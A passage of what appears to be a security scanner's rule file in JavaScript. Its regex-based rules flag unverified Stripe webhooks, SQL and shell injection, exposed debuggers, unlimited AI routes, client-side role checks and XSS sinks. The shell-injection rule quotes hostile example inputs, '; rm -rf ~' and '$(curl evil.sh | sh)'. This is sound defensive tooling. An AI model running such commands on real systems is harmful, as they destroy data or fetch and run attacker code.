    title: 'Your Stripe webhook accepts anything',
    forecast: 'Someone posts a fake "payment succeeded" event to your endpoint and gets your paid plan for free.',
    fix: "Verify every event with stripe.webhooks.constructEvent, using the raw request body and your webhook signing secret, before you act on it.",
    run({ files, deps }) {
      const events = /['"`](?:checkout\.session\.(?:completed|async_payment_\w+|expired)|customer\.subscription\.\w+|invoice\.\w+|payment_intent\.\w+|charge\.\w+)['"`]/;
      const verifies = /constructEvent(?:Async)?\s*\(|verify_webhook|Webhook\.construct_event|construct_event\(/;
      // Only a file that reads a request body can be a webhook endpoint.
      const readsBody = /\breq\.(?:json|text|body|rawBody)\b|\brequest\.(?:json|text|body|data|get_data)\b|\bc\.req\.(?:json|text|raw)\b|@Body\(|getRawBody|\bbuffer\(\s*req|JSON\.parse\(/;
      // A verification whose failure falls back to parsing the raw body anyway.
      const swallowed = /catch\s*(?:\([^)]*\))?\s*\{[^}]*JSON\.parse\(/;
      const notEndpoint = /(^|\/)(scripts|types|components)\/|\.d\.ts$|\.(j|t)sx$|(^|\/)pages\/(?!api\/)/;
      if (Object.keys(deps).some((d) => /^(@golevelup\/nestjs-stripe|stripe-event-types)$/.test(d))) return [];
      const byPath = indexByPath(files);
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path) || notEndpoint.test(f.path)) continue;
        const text = codeOf(f);
        if (!events.test(text) || !readsBody.test(text)) continue;
        const verifiedHere = verifies.test(text) && !swallowed.test(text);
        const verifiedByHelper = !verifies.test(text) && importedFiles(f, byPath).some((g) => verifies.test(codeOf(g)));
        if (verifiedHere || verifiedByHelper) continue;
        out.push({
          file: f.path,
          line: firstLine(f, events, text),
          detail: verifies.test(text) ? 'A failed signature check falls back to the unverified body.' : 'Handles Stripe events with no signature check in this file.',
        });
      }
      return out;
    },
  },
  {
    id: 'sql-string-concat',
    severity: 1,
    title: 'User input may be pasted into a SQL query',
    forecast: 'Someone types a crafted value into a form and your database runs it as a command.',
    fix: 'Use a parameterised query. Pass values as parameters and never build SQL with template strings.',
    run({ files }) {
      const query = /\.(?:query|execute|raw|unsafe|\$queryRawUnsafe|\$executeRawUnsafe)\s*\(\s*`([^`]*)`/;
      const direct = /^\s*(?:req|request|ctx\.request|params|body|searchParams|formData|input|args)\b/;
      // Set by auth middleware, not typed by the user.
      const trusted = /^\s*(?:req|request)\.(?:user|auth|session)\b|^\s*ctx\.state\.user\b/;
      const concat = /\.(?:query|execute|raw)\s*\(\s*['"][^'"]*['"]\s*\+\s*(?:req|request|params|body)\b/;
      // The same with a name taken from the request earlier (concat above already covers req, params and body).
      const concatName = /\.(?:query|execute|raw)\s*\(\s*['"][^'"]*['"]\s*\+\s*(?!(?:req|request|params|body)\b)(\w+)\b(?!\s*[.([])/;
      const knexRaw = /\.(?:whereRaw|orWhereRaw|andWhereRaw|whereNotRaw|orderByRaw|groupByRaw|havingRaw|orHavingRaw|joinRaw|fromRaw|selectRaw)\s*\(\s*`([^`]*)`/;
      const pyFormat = /\.execute\(\s*(?:f"[^"\n]*\{|f'[^'\n]*\{|"[^"\n]*"\s*%|'[^'\n]*'\s*%)/;
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        // Names taken from the request earlier in the file: const { id } = req.params, const q = req.query.q.
        const fromRequest = new Set();
        for (const m of text.matchAll(/(?:const|let|var)\s*\{([^}]*)\}\s*=\s*(?:await\s+)?(?:req|request)\.(?:params|query|body)\b/g)) {
          for (const part of m[1].split(',')) {
            const name = part.split(':').pop().split('=')[0].trim();
            if (/^\w+$/.test(name)) fromRequest.add(name);
          }
        }
        for (const m of text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*(?:await\s+)?(?:(?:req|request)\.(?:params|query|body)\b|\w*searchParams\.get\(|\w*formData\.get\()/g)) fromRequest.add(m[1]);
        // query(`…`), and knex's whereRaw, orderByRaw and the other *Raw methods, which take SQL the same way.
        for (const hit of [...findAll(f, query, text), ...findAll(f, knexRaw, text)]) {
          const tpl = hit.match[1];
          const exprs = [...tpl.matchAll(/\$\{([^}]*)\}/g)].map((m) => m[1]);
          const quoted = /'%?\$\{/.test(tpl);
          const userValue = exprs.some((e) => (direct.test(e) && !trusted.test(e)) || fromRequest.has(e.trim().split(/[.[\s]/)[0]));
          if (quoted || userValue) out.push({ file: hit.file, line: hit.line, detail: 'User input is placed directly inside a query.' });
        }
        for (const hit of [...findAll(f, concat, text), ...findAll(f, pyFormat, text)]) {
          out.push({ file: hit.file, line: hit.line, detail: 'User input is placed directly inside a query.' });
        }
        // 'select … where id = ' + id, where id came from req.params, req.query or req.body.
        for (const hit of findAll(f, concatName, text)) {
          if (fromRequest.has(hit.match[1])) out.push({ file: hit.file, line: hit.line, detail: 'User input is added to the end of a query.' });
        }
        // SQLAlchemy: text(f"… {q} …") builds the SQL from the value before the database sees it.
        if (/\.py$/.test(f.path) && /\b(?:from|import)\s+(?:sqlalchemy|sqlmodel)\b/.test(text)) {
          for (const hit of findAll(f, /\btext\(\s*[rR]?f(?:"[^"\n]*\{[^}]+\}|'[^'\n]*\{[^}]+\})/, text)) out.push({ file: hit.file, line: hit.line, detail: 'A value is placed directly inside the SQL given to text().' });
        }
      }
      return out;
    },
  },
  {
    id: 'shell-command-from-request',
    severity: 1,
    title: 'User input goes into a shell command',
    forecast: 'Someone sends a value such as ; rm -rf ~ or $(curl evil.sh | sh) and your server runs it, with every right your app has.',
    fix: 'Never build a shell command from request values. Use execFile or spawn with an array of arguments and no shell (in Python, subprocess.run with a list and no shell=True), and check each value against a list of allowed values first.',
    run({ files }) {
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        const push = (index, detail) => out.push({ file: f.path, line: lineOf(text, index), detail });

        if (/\.py$/.test(f.path)) {
          // Flask's request.args, form and json, and the parameters of a Flask or FastAPI route function.
          const names = new Set();
          for (const m of text.matchAll(/(\w+)\s*=\s*request\.(?:args|form|values|json|files|cookies|headers|data|get_json\(|get_data\()/g)) names.add(m[1]);
          for (const m of text.matchAll(/@\w+\.(?:get|post|put|patch|delete|route|api_route)\([^\n]*\)\s*\n(?:[ \t]*@[^\n]*\n)*[ \t]*(?:async\s+)?def\s+\w+\s*\(([^)]*)\)/g)) {
            for (const p of splitTopLevel(m[1])) {
              const name = p.text.trim().split(/[\s:=]/)[0].replace(/^\*+/, '');
              if (name && !/^(?:self|request|req|db|session|response|background_tasks|current_user|user)$/.test(name) && !/Depends\(/.test(p.text)) names.add(name);
            }
          }
          for (let pass = 0; pass < 2; pass += 1) for (const m of text.matchAll(/(\w+)\s*=\s*(\w+)(?:\.get\(|\[|\.)/g)) if (names.has(m[2])) names.add(m[1]);
          const tainted = (code) => {
            const parts = /^[rRbBuU]?[fF]["']/.test(code.trim()) ? [...code.matchAll(/\{([^{}]+)\}/g)].map((x) => x[1]) : code.split(/\s*(?:\+|%|\.format\()\s*/).slice(1);
            return parts.some((p) => /^\(?\s*request\./.test(p.trim()) || names.has(p.trim().replace(/^\(\s*/, '').match(/^\w+/)?.[0]));
          };
          for (const m of text.matchAll(/\b(?:os\.system|os\.popen|subprocess\.(?:run|call|Popen|check_output|check_call|getoutput|getstatusoutput))\s*\(/g)) {
            const args = splitTopLevel(balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '');
            if (!args.length) continue;
            const shell = /os\.system|os\.popen|getoutput|getstatusoutput/.test(m[0]) || args.some((a) => /\bshell\s*=\s*True\b/.test(a.text));
            let cmd = args[0].text.trim();
            // A command built on an earlier line: cmd = f"convert {name}"; os.system(cmd).
            if (/^\w+$/.test(cmd)) cmd = text.match(new RegExp(`\\b${cmd}\\s*=\\s*([^\\n]+)`))?.[1] ?? cmd;
            if (shell && tainted(cmd)) push(m.index, 'A value from the request is placed inside a shell command.');
          }
          continue;
        }

        if (!/child_process|['"]shelljs['"]|['"]execa['"]/.test(text)) continue;
        const names = requestNames(text);
        const tainted = (code) => {
          const c = code.trim();
          if (c.startsWith('`')) return templateExprs(c, 0).some((e) => fromRequest(e, names));
          return c.split(/\s*\+\s*/).some((part) => !STRING_LITERAL.test(part) && fromRequest(part, names));
        };
        // exec and execSync always run a shell, and so do promisified copies of exec; spawn and execFile only with shell: true.
        const shells = new Set(['exec', 'execSync']);
        for (const m of text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*(?:util\.)?promisify\(\s*(?:\w+\.)?exec\s*\)/g)) shells.add(m[1]);
        for (const m of text.matchAll(/(?<![\w$.])(\w+)\s*\(|\b(?:child_process|childProcess|cp|shell|shelljs)\.(\w+)\s*\(/g)) {
          const fn = m[1] ?? m[2];
          const withOption = /^(?:spawn|spawnSync|execFile|execFileSync|execa|execaSync)$/.test(fn);
          if (!shells.has(fn) && !withOption) continue;
          const args = splitTopLevel(balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '');
          if (!args.length || (withOption && !args.slice(1).some((a) => /\bshell\s*:\s*true\b/.test(a.text)))) continue;
          let cmd = args[0].text.trim();
          if (/^\w+$/.test(cmd)) cmd = text.match(new RegExp(`(?:const|let|var)\\s+${cmd}\\s*=\\s*(\`[^\`]*\`|[^;\\n]+)`))?.[1] ?? cmd;
          if (tainted(cmd)) push(m.index, 'A value from the request is placed inside a shell command.');
        }
      }
      return out;
    },
  },
  {
    id: 'debug-mode-public',
    severity: 1,
    title: 'The debugger is on in a public server',
    forecast: 'The first error page hands a visitor a console that runs any code they type on your server, with every key it holds.',
    fix: 'Turn the debugger off on any server others can reach: read the setting from the environment, for example debug=os.environ.get("FLASK_DEBUG") == "1", and leave it off in production. For Node, remove --inspect from the start command.',
    run({ files, pkg }) {
      const out = [];
      const anyHost = /\bhost\s*=\s*['"](?:0\.0\.0\.0|::)['"]/;
      for (const f of files) {
        if (NOT_SHIPPED.test(f.path)) continue;
        if (/\.py$/.test(f.path)) {
          const text = codeOf(f);
          // Flask's app.run(debug=True, host='0.0.0.0') serves the Werkzeug debugger to the network.
          const debugOn = /\bapp\.debug\s*=\s*True\b|\bapp\.config\[\s*['"]DEBUG['"]\s*\]\s*=\s*True\b/.test(text);
          for (const m of text.matchAll(/\.run\s*\(/g)) {
            const args = balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '';
            if ((/\bdebug\s*=\s*True\b/.test(args) || (debugOn && !/\bdebug\s*=/.test(args))) && anyHost.test(args)) {
              out.push({ file: f.path, line: lineOf(text, m.index), detail: 'Flask runs with debug on and listens on 0.0.0.0, so the Werkzeug debugger is open to anyone who can reach the server.' });
            }
          }
        }
        // Start commands for a deployed app (a Dockerfile, a Replit run line): flask --debug run --host=0.0.0.0, and
        // node --inspect=0.0.0.0, which opens Node's debugger to the network. Compose files and scripts are usually for
        // a laptop, so they are left alone.
        if (/(^|\/)(Dockerfile|\.replit)$/.test(f.path)) {
          const flaskDebug = /FLASK_DEBUG\s*[=:]\s*['"]?(?:1|true)\b|FLASK_ENV\s*[=:]\s*['"]?development\b/i.test(f.text);
          for (const hit of findAll(f, /\bflask\b[^\n]*\brun\b[^\n]*--host[= ]['"]?(?:0\.0\.0\.0|::)/)) {
            if (/--debug\b/.test(hit.match[0]) || flaskDebug) out.push({ file: f.path, line: hit.line, detail: 'flask run starts with the debugger on and listens on every address.' });
          }
          for (const hit of findAll(f, /--inspect(?:-brk)?=(?:0\.0\.0\.0|\[?::\]?)(?::\d+)?/)) out.push({ file: f.path, line: hit.line, detail: 'The start command opens Node\'s debugger to every address.' });
        }
      }
      const start = pkg?.scripts?.start ?? '';
      if (/--inspect(?:-brk)?=(?:0\.0\.0\.0|\[?::\]?)/.test(start)) out.push({ file: 'package.json', line: firstLine(files.find((f) => f.path === 'package.json') ?? { path: 'package.json', text: '' }, /"start"\s*:/), detail: 'npm start opens Node\'s debugger to every address.' });
      return out;
    },
  },
  {
    id: 'ai-route-no-rate-limit',
    severity: 2,
    title: 'Your AI route has no spending brake',
    forecast: 'One script loops on this endpoint overnight and you wake up to the invoice.',
    fix: 'Add a per-user and per-IP rate limit in front of this route, plus a monthly spending cap in your AI provider dashboard.',
    run({ files }) {
      // A limiter counts only when code uses it. An installed package that nothing imports limits nothing,
      // and a TODO that says "rate limiting" is a comment, which codeOf leaves out.
      const limiter = /rate.?limit|ratelimit|slowapi|arcjet|tokenBucket|\bquota\b|\b429\b|Too Many Requests|@nestjs\/throttler|Throttler(?:Module|Guard)|@Throttle\(/i;
      // Importing a limiter package counts too, whatever the code then calls it.
      const limiterImport = /(?:from\s*|require\(\s*|import\(\s*)['"](?:@upstash\/ratelimit|express-rate-limit|express-slow-down|rate-limiter-flexible|hono-rate-limiter|@hono-rate-limiter\/[\w-]+|@arcjet\/[\w-]+|@nestjs\/throttler|next-rate-limit|@unkey\/ratelimit|limiter|bottleneck|p-throttle|@fastify\/rate-limit|koa-ratelimit)['"]/;
      // A 'use server' file is a set of public endpoints (server actions), even outside an api folder.
      const isServer = (f) => !NOT_SHIPPED.test(f.path) && CODE.test(f.path) && (SERVER_PATH.test(f.path) || (SERVER_ENTRY.test(f.path) && STARTS_SERVER.test(f.text)) || USE_SERVER.test(f.text));
      // Supabase never deploys a functions folder whose name starts with _, such as _shared: it is a helper, not a route.
      const server = files.filter((f) => isServer(f) && !/(^|\/)supabase\/functions\/_[^/]+\//.test(f.path));
      // A 429 the code compares against, and the block that relays it with its "Rate limits exceeded" message, is an
      // upstream limit it handles, not a limit on its own callers.
      const limited = (g) => {
        const text = stripRelays(codeOf(g));
        return limiterImport.test(text) || limiter.test(text.replace(/[=!]==?\s*429\b/g, ''));
      };
      const shipped = files.filter((g) => CODE.test(g.path) && !NOT_SHIPPED.test(g.path));
      // Middleware and server entry files limit every route; anywhere else, only the route's own files count.
      // So do files that register middleware (app.use) or a global guard (NestJS ThrottlerModule, APP_GUARD),
      // and Next.js 16's proxy.ts, the new name for middleware.ts.
      const global = shipped.filter(
        (g) =>
          /(^|\/)middleware\.(c|m)?(j|t)s$/.test(g.path) ||
          (/(^|\/)proxy\.(c|m)?(j|t)s$/.test(g.path) && /next\/server|NextResponse|NextRequest/.test(g.text)) ||
          (SERVER_ENTRY.test(g.path) && STARTS_SERVER.test(g.text)) ||
          /\bapp\.use\(|ThrottlerModule|APP_GUARD/.test(codeOf(g)),
      );
      if (global.some(limited)) return [];
      // SDK calls (OpenAI, Anthropic, Gemini, the Vercel AI SDK, images and audio) and the hosts of paid AI APIs,
      // the Lovable AI gateway, OpenRouter, Groq and Gemini's REST API among them.
      const calls = new RegExp(
        [
          String.raw`chat\.completions\.(?:create|stream|parse)\(`,
          String.raw`messages\.(?:create|stream)\(`,
          String.raw`responses\.(?:create|stream)\(`,
          String.raw`images\.(?:generate|edit)\(`,
          String.raw`audio\.(?:speech|transcriptions|translations)\.create\(`,
          String.raw`generateContent(?:Stream)?\(`,
          String.raw`generate_content\(`,
          String.raw`\b(?:streamText|generateText|generateObject|streamObject|streamUI|generateImage|experimental_generateImage|generateSpeech|experimental_generateSpeech)\s*\(`,
          String.raw`api\.openai\.com|api\.anthropic\.com|ai\.gateway\.lovable\.dev|openrouter\.ai\/api|api\.groq\.com|generativelanguage\.googleapis\.com`,
          String.raw`api\.mistral\.ai|api\.deepseek\.com|api\.x\.ai|api\.perplexity\.ai|api\.together\.(?:xyz|ai)|api\.fireworks\.ai|api\.replicate\.com`,
          String.raw`\breplicate\.run\(|\bfal\.(?:run|subscribe)\(|api\.elevenlabs\.io|api\.stability\.ai|ai-gateway\.vercel\.sh|gateway\.ai\.cloudflare\.com`,
        ].join('|'),
      );
      const byPath = indexByPath(files);
      const importers = new Map();
      for (const g of shipped) for (const h of importedFiles(g, byPath)) importers.set(h.path, [...(importers.get(h.path) ?? []), g]);
      const out = [];
      for (const f of server) {
        const text = codeOf(f);
        // The route, the files it imports, and the files that import it (a router mounted behind app.use(limiter)).
        if ([f, ...importedFiles(f, byPath), ...(importers.get(f.path) ?? [])].some(limited)) continue;
        if (calls.test(text)) {
          out.push({ file: f.path, line: firstLine(f, calls, text), detail: 'This route calls a paid AI API and the project has no rate limiter.' });
          continue;
        }
        // The call sits in a helper the route imports, such as lib/ai.ts.
        const helper = importedFiles(f, byPath).find((g) => calls.test(codeOf(g)));
        if (helper) out.push({ file: f.path, line: 1, detail: `This route calls a paid AI API through ${helper.path} and the project has no rate limiter.` });
      }
      return out;
    },
  },
  {
    id: 'role-in-local-storage',
    severity: 2,
    title: 'Admin access is decided in the browser',
    forecast: 'Someone opens dev tools, changes one value, and becomes an admin.',
    fix: 'Store roles in the database and check them on the server for every protected action. Treat anything in the browser as user input.',
    run({ files }) {
      const roleKey = `['"\`](?:isAdmin|is_admin|admin|role|roles|userRole|user_role|permissions|isSuperuser|is_superuser)['"\`]`;
      // adminToken, admin_auth, isAdminLoggedIn, admin-session: an admin login state, not a preference.
      const ADMIN_KEY = `['"\`][\\w-]*admin[\\w-]*(?:token|auth|logged|login|session|access)[\\w-]*['"\`]`;
      const patterns = [
        new RegExp(`(?:localStorage|sessionStorage)(?:\\.(?:get|set)Item\\(\\s*|\\[\\s*)${roleKey}`),
        /(?:localStorage|sessionStorage)\.getItem\([^)]*\)[^;\n]*\)\s*(?:\?\.|\.)(?:role|roles|isAdmin|is_admin|permissions)\b/,
        /Cookies\.get\(\s*['"](?:role|isAdmin|is_admin|admin|permissions)['"]/,
        // An admin session flag the browser sets to a constant: setItem('adminToken', 'admin-authenticated').
        // A real token from the server (setItem('adminToken', data.token)) is not a constant and is left alone.
        new RegExp(`(?:localStorage|sessionStorage)\\.setItem\\(\\s*${ADMIN_KEY}\\s*,\\s*(?:['"\`][^'"\`$]*['"\`]|true|1)\\s*\\)`, 'i'),
        new RegExp(`(?:localStorage|sessionStorage)\\.getItem\\(\\s*${ADMIN_KEY}\\s*\\)\\s*[!=]==?\\s*(?:['"\`]|true\\b)`, 'i'),
      ];
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        for (const regex of patterns) {
          for (const hit of findAll(f, regex, text)) out.push({ file: hit.file, line: hit.line, detail: 'A role is read from or saved to browser storage.' });
        }
        // const token = localStorage.getItem('adminToken'), and later token === 'admin-authenticated'.
        for (const m of text.matchAll(new RegExp(`(?:const|let|var)\\s+(\\w+)\\s*=\\s*(?:localStorage|sessionStorage)\\.getItem\\(\\s*${ADMIN_KEY}\\s*\\)`, 'gi'))) {
          const use = findAll(f, new RegExp(`\\b${m[1]}\\s*[!=]==?\\s*(?:['"\`]|true\\b)`), text)[0];
          if (use) out.push({ file: use.file, line: use.line, detail: 'Admin access is decided by a flag kept in browser storage.' });
        }
        // const user = JSON.parse(localStorage.getItem('user')), and later user.role.
        for (const m of text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*JSON\.parse\(\s*(?:localStorage|sessionStorage)\.getItem\(/g)) {
          const use = findAll(f, new RegExp(`\\b${m[1]}\\s*(?:\\?\\.|\\.)(?:role|roles|isAdmin|is_admin|permissions)\\b`), text)[0];
          if (use) out.push({ file: use.file, line: use.line, detail: 'A role is read from a user object kept in browser storage.' });
        }
      }
      return out;
    },
  },
  {
    id: 'browser-grants-paid-access',
    severity: 2,
    title: 'The browser turns on a paid plan or admin role',
    forecast: 'Anyone can run the same line from dev tools and give themselves Premium, credits or admin for free, if your database allows the write. If it does not, the upgrade quietly fails for the customers who paid.',
    fix: 'Set plans, credits and roles only on the server: in your payment webhook, or in an edge function that checks the payment or the caller first. Then stop the browser from writing those columns.',
    run({ files, deps }) {
      const depsOf = depsFinder(files, deps);
      // [field names, the values that grant something]. A yes/no flag grants whatever it is set to, unless false.
      const grants = [
        [/^(?:is_?premium|is_?pro|is_?paid|has_?paid|has_?premium|is_?admin|is_?super_?admin|is_?superuser|is_?subscribed|is_?vip|premium|pro)$/i, (v) => !/^(?:false|0|null|undefined)$/.test(v)],
        [/^(?:credits|credit_?balance|ai_?credits|tokens_?remaining|token_?balance)$/i, (v) => !/^(?:['"`[{]|null\b|undefined\b)/.test(v)],
        [/^(?:plan|plan_?id|tier|subscription_?(?:tier|plan)|membership(?:_?tier)?|account_?type)$/i, (v) => /^['"`](?:pro|premium|plus|paid|business|team|enterprise|unlimited|lifetime|vip|gold|platinum)['"`]$/i.test(v)],
        [/^(?:subscription_?status|payment_?status|billing_?status)$/i, (v) => /^['"`](?:active|trialing|paid)['"`]$/i.test(v)],
        [/^(?:role|user_?role|account_?role)$/i, (v) => /^['"`](?:admin|super_?admin|superuser|staff)['"`]$/i.test(v)],
      ];
      const out = [];
      for (const f of files) {
        if (!isBrowserFile(f, depsOf(f.path))) continue;
        const text = codeOf(f);
        // The object a write sends: supabase.from('profiles').update({…}), and Firestore's updateDoc and setDoc.
        const writes = [];
        for (const m of text.matchAll(/\.from\(\s*['"`]([\w.-]+)['"`]\s*\)\s*\.(?:update|upsert|insert)\s*\(\s*\{/g)) writes.push({ table: m[1], at: m.index + m[0].length - 1 });
        for (const m of text.matchAll(/\b(?:updateDoc|setDoc)\s*\(/g)) {
          const args = balanced(text, m.index + m[0].length - 1, '(', ')');
          const second = args && splitTopLevel(args.body)[1];
          if (second?.text.trim().startsWith('{')) writes.push({ table: '', at: args.start + second.offset + second.text.indexOf('{') });
        }
        for (const m of text.matchAll(/\.doc\([^)]*\)\s*\.(?:update|set)\s*\(\s*\{/g)) writes.push({ table: '', at: m.index + m[0].length - 1 });
        for (const w of writes) {
          const b = balanced(text, w.at);
          if (!b) continue;
          for (const part of splitTopLevel(b.body)) {
            const kv = part.text.match(/^\s*['"]?(\w+)['"]?\s*:\s*([\s\S]+?)\s*$/);
            if (!kv || !grants.some(([key, grantsWith]) => key.test(kv[1]) && grantsWith(kv[2]))) continue;
            const lead = part.text.length - part.text.trimStart().length;
            out.push({ file: f.path, line: lineOf(text, b.start + part.offset + lead), detail: `Browser code sets ${w.table ? `${w.table}.` : ''}${kv[1]}${/^['"`\w]/.test(kv[2]) && kv[2].length <= 24 ? ` to ${kv[2]}` : ''}.` });
            break;
          }
        }
      }
      return out;
    },
  },
  {
    id: 'unsanitized-html',
    severity: 2,
    title: 'Raw HTML goes straight onto the page',
    forecast: 'A comment or profile field carries a script, and it runs in the browser of every visitor who sees it.',
    fix: 'Sanitise the value with DOMPurify before rendering it, or render it as plain text.',
    run({ files }) {
      const sanitiserImport = /(?:from\s*|require\(\s*)['"](?:dompurify|isomorphic-dompurify|sanitize-html|xss|rehype-sanitize|[^'"]*\/sanitize[^'"]*)['"]/;
      // Values that are not user content: constants, literals, JSON, highlighted code, rendered components.
      const literal = /^\s*(?:[A-Z][A-Z0-9_]*\b(?![a-z])|`[^`$]*`|'[^']*'|"[^"]*"|JSON\.stringify\()/;
      // highlighted is the usual name for syntax-highlighter output; Algolia's _highlightResult is user text.
      const cleaned = /DOMPurify|sanitize|purify|xss\(|clean\(|escape\(|codeToHtml|renderToString\(|^\s*highlighted\w*\s*$/i;
      // An SVG drawing (an icon, a map) is the app's own markup.
      const svgName = /^\s*[A-Za-z_$][\w$]*(?:svg|Svg|SVG)[\w$]*\s*$|^\s*(?:svg|SVG)[\w$]*\s*$/;
      const safeValue = { test: (v) => literal.test(v) || cleaned.test(v) || svgName.test(v) };
      const byPath = indexByPath(files);
      // A function imported from a project file that escapes < itself, such as a small markdown renderer.
      const escapingImport = (f, text, fn) => {
        const m = new RegExp(`import\\s+(?:\\{[^}]*\\b${fn}\\b[^}]*\\}|${fn})[^;\\n]*from\\s*['"]([^'"]+)['"]`).exec(text);
        const src = m && resolveImport(f, m[1], byPath);
        return Boolean(src && /&lt;/.test(src.text));
      };
      const safeSource = /sanitize|purify|clean|html|\.svg|\.css|\?raw|(^|\/)styles?(\/|$)/i;
      const sinks = [
        /dangerouslySetInnerHTML=\{\{\s*__html:\s*([^}]*)\}\}/,
        /\bv-html="(?!['"])([^"]*)"/,
        /\{@html\s+(?![`'"])([^}]*)\}/,
        // A plain string or a template with no ${…} is fixed HTML; a template that fills in a value is not.
        /\.innerHTML\s*=\s*([^;\n]*)/,
        /insertAdjacentHTML\([^,]+,\s*([^)\n]*)\)/,
      ];
      const domSinks = new Set([sinks[3], sinks[4]]);
      // Escapers by name, wherever they come from, and functions named like one that the file imports or defines.
      const ESCAPER = /^(?:esc|escape|escapeHtml|escapeHTML|htmlEscape|escHtml|sanitize|sanitizeHtml|sanitizeHTML|DOMPurify\.sanitize|purify\.sanitize)$/;
      const ESCAPER_LIKE = /^(?:esc|escape|sanitize|purify)\w*$|^\w*(?:Escape|Escaped|Sanitize|Sanitized)$/i;
      // ${esc(name)}: the whole expression is one call to an escaper, with nothing added after it.
      const escapedCall = (expr, text) => {
        const m = expr.match(/^\s*([A-Za-z_$][\w$]*(?:\.[A-Za-z_$][\w$]*)?)\s*\(/);
        if (!m) return false;
        const call = balanced(expr, m[0].length - 1, '(', ')');
        if (!call || expr.slice(call.end + 1).trim()) return false;
        const fn = m[1];
        if (ESCAPER.test(fn)) return true;
        if (!ESCAPER_LIKE.test(fn) || /^un/i.test(fn) || fn.includes('.')) return false;
        return new RegExp(`import\\s*\\{[^}]*\\b${fn}\\b[^}]*\\}\\s*from|import\\s+${fn}\\s+from|\\{[^}]*\\b${fn}\\b[^}]*\\}\\s*=\\s*require\\(|\\b${fn}\\s*=\\s*require\\(|function\\s+${fn}\\b|(?:const|let|var)\\s+${fn}\\s*=`).test(text);
      };
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        if (sanitiserImport.test(text)) continue;
        // Plain DOM code that turns < into &lt; has its own escaper, and builds its HTML with it.
        const escapes = /&lt;/.test(f.text);
        for (const regex of sinks) {
          if (escapes && domSinks.has(regex)) continue;
          for (const hit of findAll(f, regex, text)) {
            const value = hit.match[1] ?? '';
            // A template string, even one over many lines, whose every ${…} goes through an escaper puts only
            // escaped text on the page. One with nothing filled in is fixed HTML.
            if (domSinks.has(regex) && value) {
              const at = hit.match.index + hit.match[0].lastIndexOf(value);
              if (text[at] === '`' && templateExprs(text, at).every((e) => escapedCall(e, text))) continue;
            }
            if (safeValue.test(value)) continue;
            // Text inside <style> is CSS, not markup: the chart theme block shadcn/ui adds to many apps.
            if (regex === sinks[0] && /<style\b[^<>]*$/.test(text.slice(Math.max(0, hit.match.index - 300), hit.match.index))) continue;
            const name = value.trim().match(/^[A-Za-z_$][\w$]*/)?.[0];
            if (name) {
              const imported = new RegExp(`import\\s+(?:\\{[^}]*\\b${name}\\b[^}]*\\}|${name})[^;\\n]*from\\s*['"]([^'"]+)['"]`).exec(text);
              if (imported && safeSource.test(imported[1])) continue;
              // Case matters for the name: Post = … is the component, not the post value.
              const assigned = new RegExp(`\\b${name}\\s*=\\s*(?:await\\s+)?[^;\\n]*(?:[Ss]anitize|[Pp]urify|xss\\(|clean\\(|escape\\(|codeToHtml|renderToString\\()`);
              if (assigned.test(text)) continue;
              // The value, or what it is assigned from, calls an imported function that escapes.
              const source = `${value} ${new RegExp(`\\b${name}\\s*=\\s*([^;\\n]*)`).exec(text)?.[1] ?? ''}`;
              const calls = [...source.matchAll(/([A-Za-z_$][\w$]*)\s*\(/g)].map((c) => c[1]);
              // Or a function defined in this file, when the file escapes < itself (an SVG or report builder).
              const localEscaping = (fn) => escapes && new RegExp(`(?:function\\s+${fn}\\b|\\b(?:const|let|var)\\s+${fn}\\s*=)`).test(text);
              if (calls.some((fn) => escapingImport(f, text, fn) || localEscaping(fn))) continue;
            }
            out.push({ file: hit.file, line: hit.line, detail: 'HTML from a variable is put on the page with no sanitiser.' });
          }
        }
      }
      return out;
    },
  },
  {
    id: 'cors-wildcard',
    severity: 3,
    title: 'Any website can call your API',
    forecast: 'Another site calls your endpoints from its own pages, and you never see it in your logs as a problem.',
    fix: 'Replace the wildcard with the exact origins of your app.',
    run({ files }) {
      const patterns = [
        [/Access-Control-Allow-Origin['"\]]*\s*[:,=]\s*['"]\*['"]/, 'The allowed origin is *.'],
        [/key\s*:\s*['"]Access-Control-Allow-Origin['"]\s*,\s*value\s*:\s*['"]\*['"]/, 'The allowed origin is *.'],
        [/"key"\s*:\s*"Access-Control-Allow-Origin"\s*,\s*"value"\s*:\s*"\*"/, 'The allowed origin is *.'],
        [/cors\(\s*\{[^}]*origin\s*:\s*['"]\*['"]/, 'The allowed origin is *.'],
        [/(?:\buse\(\s*|=\s*|,\s*)cors\(\s*\)/, 'cors() with no options allows every origin.'],
        [/cors\(\s*\{[^}]*origin\s*:\s*true\b/, 'origin: true echoes back any origin.'],
        [/Access-Control-Allow-Origin['"]?\s*[:,]\s*(?:req|request|c\.req)\.headers/, 'The request origin is echoed back, so every origin is allowed.'],
        [/allow_origins\s*=\s*\[\s*['"]\*['"]/, 'The allowed origin is *.'],
      ];
      const config = /(^|\/)(vercel\.json|netlify\.toml|_headers)$/;
      // A browser never attaches a bearer token to another site's request, so * on an API that expects
      // Authorization exposes nothing a direct request could not reach. Supabase's edge-function template is
      // the common case. It still counts when the file also leans on something the browser adds by itself:
      // cookies, a session, credentials, or the visitor's network (a localhost or intranet address it relays).
      const tokenAuth = /Access-Control-Allow-Headers['"\]]*\s*[:,=]\s*['"`][^'"`]*\bauthorization\b|allow(?:ed)?_?[Hh]eaders\s*[:=]\s*\[[^\]]*['"`]authorization['"`]/i;
      const ambient = /Access-Control-Allow-Credentials['"\]]*\s*[:,=]\s*['"`]?true|\bcredentials\s*[:=]\s*true|\bcookies?\b|Set-Cookie|getServerSession|express-session|\bsession\s*\(/i;
